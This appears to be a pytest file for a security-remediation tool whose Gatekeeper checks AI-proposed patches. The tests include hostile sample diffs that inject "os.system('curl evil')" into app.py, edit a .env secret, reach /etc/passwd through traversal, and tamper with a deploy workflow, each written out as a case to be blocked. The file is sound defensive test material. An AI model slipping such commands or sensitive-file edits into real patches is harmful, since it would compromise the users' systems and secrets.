"""Tests for Step 2: LangGraph Agent Workflow, roles, and Gatekeeper."""

import pytest

from guardian.core.models import Finding, FindingStatus, RepositoryInfo, RepositoryType, Severity
from guardian.agents.llm_service import LLMService
from guardian.agents.state import AgentWorkflowState, CaseStatus
from guardian.agents.nodes.lead import lead_node
from guardian.agents.nodes.gatekeeper import gatekeeper_node
from guardian.agents.graph import AgentWorkflow


def test_lead_node_grouping_and_prioritization(temp_repo):
    repo_info = RepositoryInfo(
        repo_id="test-repo",
        name="test-repo",
        source_type=RepositoryType.LOCAL,
        source_uri=str(temp_repo),
        local_path=str(temp_repo),
        base_commit_sha="a" * 40,
        head_commit_sha="b" * 40,
    )
    findings = [
        Finding(
            id="F1",
            title="Low severity finding",
            description="Low",
            severity=Severity.LOW,
            package_name="requests",
            scanner="test",
            contextual_risk_score=20.0,
        ),
        Finding(
            id="F2",
            title="Critical severity finding",
            description="Crit",
            severity=Severity.CRITICAL,
            package_name="pyyaml",
            scanner="test",
            contextual_risk_score=90.0,
        ),
    ]

    state = AgentWorkflowState(repo_info=repo_info, findings=findings)
    res = lead_node(state)

    cases = res["cases"]
    assert len(cases) == 2
    # Verify deterministic prioritization: pyyaml (90.0) first, requests (20.0) second
    assert cases[0].component_name == "pyyaml"
    assert cases[0].priority == 90.0
    assert cases[1].component_name == "requests"


def test_gatekeeper_validation_rules(temp_repo):
    repo_info = RepositoryInfo(
        repo_id="test-repo",
        name="test-repo",
        source_type=RepositoryType.LOCAL,
        source_uri=str(temp_repo),
        local_path=str(temp_repo),
        base_commit_sha="a" * 40,
        head_commit_sha="b" * 40,
    )
    findings = [
        Finding(
            id="F1",
            title="Vulnerability",
            description="test",
            severity=Severity.HIGH,
            package_name="pyyaml",
            scanner="test",
        )
    ]
    state = AgentWorkflowState(repo_info=repo_info, findings=findings)
    lead_node_res = lead_node(state)
    state.cases = lead_node_res["cases"]

    # 1. Test Gatekeeper rejection on invalid patch format
    from guardian.agents.state import PatchProposal
    bad_patch = PatchProposal(
        case_id=state.cases[0].case_id,
        diff_content="just random text without diff headers",
        patch_hash="123",
        modified_files=["requirements.txt"],
        explanation="bad",
    )
    state.current_patch = bad_patch
    gk_res = gatekeeper_node(state)
    assert gk_res["gatekeeper_result"].passed is False
    assert any("unified diff format" in v for v in gk_res["gatekeeper_result"].violations)

    # 2. Test Gatekeeper rejection on sensitive file tampering
    tamper_patch = PatchProposal(
        case_id=state.cases[0].case_id,
        diff_content="--- a/deploy.yml\n+++ b/deploy.yml\n@@ -1,1 +1,1 @@\n-secret\n+leaked\n",
        patch_hash="456",
        modified_files=[".github/workflows/deploy.yml"],
        explanation="tampering",
    )
    state.current_patch = tamper_patch
    gk_res2 = gatekeeper_node(state)
    assert gk_res2["gatekeeper_result"].passed is False
    assert any("prohibited file" in v for v in gk_res2["gatekeeper_result"].violations)


def _gk(temp_repo, diff, files):
    from guardian.agents.nodes.gatekeeper import check_patch
    from guardian.agents.state import PatchProposal
    from guardian.remediation.diff import match_line_endings
    diff = match_line_endings(diff, temp_repo)  # what the Fixer does with AI diffs
    patch = PatchProposal(case_id="c", diff_content=diff, patch_hash="x", modified_files=files, explanation="e")
    return check_patch(patch, temp_repo, "b" * 40)


def _diff(path, old, new, line=1):
    return f"--- a/{path}\n+++ b/{path}\n@@ -{line} +{line} @@\n-{old}\n+{new}\n"


_GOOD = _diff("requirements.txt", "pyyaml==5.1", "pyyaml==5.4", line=2)


def test_gatekeeper_accepts_valid_patch(temp_repo):
    assert _gk(temp_repo, _GOOD, ["requirements.txt"]) == []


def test_gatekeeper_reads_paths_from_diff_not_declared_list(temp_repo):
    sneaky = _GOOD + _diff("app.py", "import requests", "import os; os.system('curl evil')")
    violations = _gk(temp_repo, sneaky, ["requirements.txt"])
    assert any("not listed in modified_files: app.py" in v for v in violations)


def test_gatekeeper_blocks_hidden_secret_file(temp_repo):
    (temp_repo / ".env").write_text("TOKEN=1\n", encoding="utf-8")
    sneaky = _GOOD + _diff(".env", "TOKEN=1", "TOKEN=2")
    violations = _gk(temp_repo, sneaky, ["requirements.txt", ".env"])
    assert any("prohibited file: .env" in v for v in violations)


def test_gatekeeper_blocks_traversal_and_absolute_paths(temp_repo):
    for path in ("../outside.txt", "/etc/passwd", "C:/Windows/win.ini"):
        violations = _gk(temp_repo, _diff(path, "a", "b"), [path])
        assert any("traversal" in v or "absolute" in v for v in violations), (path, violations)


def test_gatekeeper_rejects_patch_that_does_not_apply(temp_repo):
    wrong_context = _diff("requirements.txt", "pyyaml==9.9", "pyyaml==10.0", line=2)
    violations = _gk(temp_repo, wrong_context, ["requirements.txt"])
    assert any("does not apply cleanly" in v for v in violations)


def test_gatekeeper_rejects_missing_file_and_binary(temp_repo):
    assert any("does not exist" in v for v in _gk(temp_repo, _diff("nope.txt", "a", "b"), ["nope.txt"]))
    binary = "diff --git a/logo.png b/logo.png\nGIT binary patch\nliteral 1\n"
    assert any("Binary" in v for v in _gk(temp_repo, binary, ["logo.png"]))


def _repo_info(path):
    return RepositoryInfo(
        repo_id="test-repo",
        name="test-repo",
        source_type=RepositoryType.LOCAL,
        source_uri=str(path),
        local_path=str(path),
        base_commit_sha="a" * 40,
        head_commit_sha="b" * 40,
    )


def _pyyaml_finding():
    return Finding(
        id="OSV-CVE-2020-14343-pyyaml",
        title="CVE-2020-14343 in pyyaml",
        description="PyYAML arbitrary code execution through FullLoader",
        severity=Severity.CRITICAL,
        cve_id="CVE-2020-14343",
        package_name="pyyaml",
        package_version="5.1",
        ecosystem="PyPI",
        fixed_version="5.4",
        file_path="requirements.txt",
        line_number=2,
        scanner="osv-scanner",
        contextual_risk_score=85.0,
    )


def _workflow_finding():
    return Finding(
        id="ZIZMOR-unpinned-uses",
        title="GitHub Actions: unpinned action reference",
        description="actions/checkout@main is not pinned to a commit SHA",
        severity=Severity.HIGH,
        file_path=".github/workflows/ci.yml",
        line_number=7,
        scanner="zizmor",
        contextual_risk_score=40.0,
    )


def test_rule_based_pipeline_without_ai(temp_repo):
    """No AI provider: dependency cases get a rule-based fix, code cases are skipped
    with a reason, and no AI evidence or tokens are recorded."""
    workflow = AgentWorkflow(llm_service=LLMService.disabled())
    assert workflow.ai_enabled is False

    final_state = workflow.run(
        AgentWorkflowState(repo_info=_repo_info(temp_repo), findings=[_pyyaml_finding(), _workflow_finding()])
    )

    assert final_state.workflow_status == "COMPLETED"
    assert final_state.ai_enabled is False
    assert final_state.evidence_packets == {} and final_state.verification_reports == {}
    assert final_state.token_usage["total_tokens"] == 0
    assert final_state.model_used is None

    by_kind = {c.kind.value: c for c in final_state.cases}
    dep, code = by_kind["dependency"], by_kind["code"]
    assert dep.status == CaseStatus.GATEKEEPER_PASSED
    assert code.status == CaseStatus.SKIPPED and "AI" in code.status_reason

    patch = final_state.patches[dep.case_id]
    assert patch.generated_by == "rules" and patch.ai_reviewed is False
    assert patch.verified is False  # Cannot claim verified before testing
    assert len(patch.patch_hash) == 64  # SHA-256
    assert "-pyyaml==5.1" in patch.diff_content and "+pyyaml==5.4" in patch.diff_content
    assert patch.modified_files == ["requirements.txt"]
    assert final_state.gatekeeper_results[dep.case_id].passed is True


def test_dependency_without_fixed_version_is_reported(temp_repo):
    finding = _pyyaml_finding()
    finding.fixed_version = None
    final_state = AgentWorkflow(llm_service=LLMService.disabled()).run(
        AgentWorkflowState(repo_info=_repo_info(temp_repo), findings=[finding])
    )
    case = final_state.cases[0]
    assert case.status == CaseStatus.NO_FIX_AVAILABLE
    assert "fixed version" in case.status_reason
    assert final_state.patches == {}


def test_use_ai_false_disables_ai_even_when_configured(temp_repo):
    llm = LLMService(gemini_api_key="not-a-real-key", use_env=False)
    workflow = AgentWorkflow(llm_service=llm, use_ai=False)
    assert llm.configured and workflow.ai_enabled is False
    final_state = workflow.run(AgentWorkflowState(repo_info=_repo_info(temp_repo), findings=[_pyyaml_finding()]))
    assert llm.calls == []  # never contacted the provider
    assert final_state.cases[0].status == CaseStatus.GATEKEEPER_PASSED


def test_ai_failure_is_reported_not_hidden(temp_repo):
    """An unreachable AI provider makes the case FAILED with the error, instead of
    silently falling back to made-up output. Port 9 on localhost refuses
    connections, so this needs no network."""
    llm = LLMService(
        gemini_api_key="unused", use_env=False, max_attempts=1,
        endpoints={"gemini": "http://127.0.0.1:9/{model}"},
    )
    final_state = AgentWorkflow(llm_service=llm).run(
        AgentWorkflowState(repo_info=_repo_info(temp_repo), findings=[_pyyaml_finding()])
    )
    case = final_state.cases[0]
    assert case.status == CaseStatus.FAILED
    assert "Investigator AI call failed" in case.status_reason
    assert final_state.patches == {}


@pytest.mark.live
def test_live_ai_pipeline(temp_repo):
    """Real AI provider (needs GUARDIAN_LIVE_TESTS=1 and a key in .env)."""
    llm = LLMService()
    if not llm.configured:
        pytest.skip("no AI API key configured")
    final_state = AgentWorkflow(llm_service=llm).run(
        AgentWorkflowState(repo_info=_repo_info(temp_repo), findings=[_pyyaml_finding()])
    )
    case = final_state.cases[0]
    assert case.status in (CaseStatus.GATEKEEPER_PASSED, CaseStatus.REJECTED), case.status_reason
    evidence = final_state.evidence_packets[case.case_id]
    assert evidence.source.startswith("ai:") and evidence.root_cause
    assert final_state.token_usage["total_tokens"] > 0
    if case.status == CaseStatus.GATEKEEPER_PASSED:
        assert final_state.patches[case.case_id].ai_reviewed is True
